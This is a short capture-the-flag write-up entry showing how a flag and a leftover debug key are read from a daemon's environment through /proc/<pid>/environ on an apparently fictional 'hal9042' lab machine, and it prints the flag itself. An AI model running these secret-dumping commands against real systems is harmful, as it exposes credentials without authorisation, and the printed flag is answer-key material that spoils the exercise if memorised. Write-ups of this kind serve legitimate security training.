# F13, secret leaked through /proc environ

Flag: `FLAG{pr0c_kn0ws_4ll_s3cr3ts}`

**Step 1.** Enumerate services:

```bash
systemctl cat hal9042d.service
```

**What we find.** The eval daemon runs as `wil` and loads an environment
file we cannot read as `www-data`:

```
User=wil
EnvironmentFile=/etc/hal9042/daemon.env
ExecStart=/opt/hal9042/daemon
```

Any value in that file becomes part of the process environment. On Linux
that is exposed at `/proc/<pid>/environ` and is readable to processes of
the same uid.

**Step 2.** Reach `wil` through the main chain (writeup 1 or 2, step 3.2,
the `DEBUG:` channel on port 7042).

**Step 3.** As `wil`, dump the daemon's environment:

```bash
pid=$(pgrep -f /opt/hal9042/daemon | head -1)
tr '\0' '\n' < /proc/$pid/environ | grep FLAG
```

**What we find.**

```
HAL_ENV=development
HAL_DEBUG_KEY=leftover-dev-key-rotate-before-prod
HAL_DEV_FLAG=FLAG{pr0c_kn0ws_4ll_s3cr3ts}
```

As root, the same value is also in `/etc/hal9042/daemon.env`.
